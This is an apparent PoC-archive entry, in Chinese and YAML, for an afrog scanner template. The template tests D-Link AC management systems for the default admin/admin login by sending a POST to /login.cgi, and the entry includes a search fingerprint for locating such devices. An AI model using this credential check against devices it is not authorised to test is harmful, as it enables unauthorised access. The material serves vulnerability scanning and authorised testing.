---
title: 'dlink-ac-default-password: D-Link AC管理系统默认账号密码'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: D-Link AC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/dlink-ac-default-password.yaml
biupoc_url: https://poc.biu.life/ti/voFzbTm99LaTcTG089ZyPV6TXv8QaT3zA8lqdj2jh_O8lok2EUKfEEi7b5KqPsDzfIKppiAXcFX3cTIK0ClnplTB-8EeD3CVwx46Zn0cZ7valrdfxQYL5Yl3R-4p
references:
- https://www.cnblogs.com/lanyincao/p/14714705.html
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/D-Link%20AC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E9%BB%98%E8%AE%A4%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81.md
- https://bdziyi.com/9056/
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E6%96%87%E5%BA%93%E3%80%91peiqi%E6%96%87%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/D-Link/D-Link%20AC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E9%BB%98%E8%AE%A4%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81.md
- https://www.hackjie.com/docs/3284.html
- https://portforward.com/d-link/passwords/
- https://www.lifewire.com/d-link-default-password-list-2619152
- https://www.dlink.com/us/en/support/faq/routers/how-do-i-change-my-dlink-routers-password
- https://19216811.how/passwords-d-link
- http://www.ol4three.com/2020/09/12/IOT/%E9%BB%98%E8%AE%A4%E8%AE%BE%E5%A4%87%E5%AF%86%E7%A0%81/
---

# dlink-ac-default-password: D-Link AC管理系统默认账号密码

> 数据来源：[BiuPoC](https://poc.biu.life/ti/voFzbTm99LaTcTG089ZyPV6TXv8QaT3zA8lqdj2jh_O8lok2EUKfEEi7b5KqPsDzfIKppiAXcFX3cTIK0ClnplTB-8EeD3CVwx46Zn0cZ7valrdfxQYL5Yl3R-4p) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：D-Link AC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

D-Link AC管理系统存在默认账号密码，可被获取敏感信息"AC集中管理平台" && body="D-Link路由器管理页"

## PoC

```yaml
id: dlink-ac-default-password

info:
  name: D-Link AC管理系统默认账号密码
  author: jijue
  severity: high
  verified: false
  description: |-
    D-Link AC管理系统存在默认账号密码，可被获取敏感信息
    "AC集中管理平台" && body="D-Link路由器管理页"
  tags: dlink,ac,default-password
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /login.cgi?set_language=CN
      body: user=admin&password=admin&selectLanguage=CN&Submit=%E7%99%BB%E9%99%86
    expression: response.status == 200 && response.body.bcontains(b"window.open('index.htm?_") && response.raw_header.ibcontains(b"set-cookie")
expression: r0()
```

独立文件：[`pocs/2025/2025_dlink-ac-default-password-d-link-ac管理系统默认账号密码.yaml`](../../pocs/2025/2025_dlink-ac-default-password-d-link-ac管理系统默认账号密码.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/dlink-ac-default-password.yaml
- https://www.cnblogs.com/lanyincao/p/14714705.html
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/D-Link%20AC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E9%BB%98%E8%AE%A4%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81.md
- https://bdziyi.com/9056/
- https://github.com/SexyBeast233/SecBooks/blob/main/%E3%80%90%E6%96%87%E5%BA%93%E3%80%91peiqi%E6%96%87%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/D-Link/D-Link%20AC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E9%BB%98%E8%AE%A4%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81.md
- https://www.hackjie.com/docs/3284.html
- https://portforward.com/d-link/passwords/
- https://www.lifewire.com/d-link-default-password-list-2619152
- https://www.dlink.com/us/en/support/faq/routers/how-do-i-change-my-dlink-routers-password
- https://19216811.how/passwords-d-link
- http://www.ol4three.com/2020/09/12/IOT/%E9%BB%98%E8%AE%A4%E8%AE%BE%E5%A4%87%E5%AF%86%E7%A0%81/
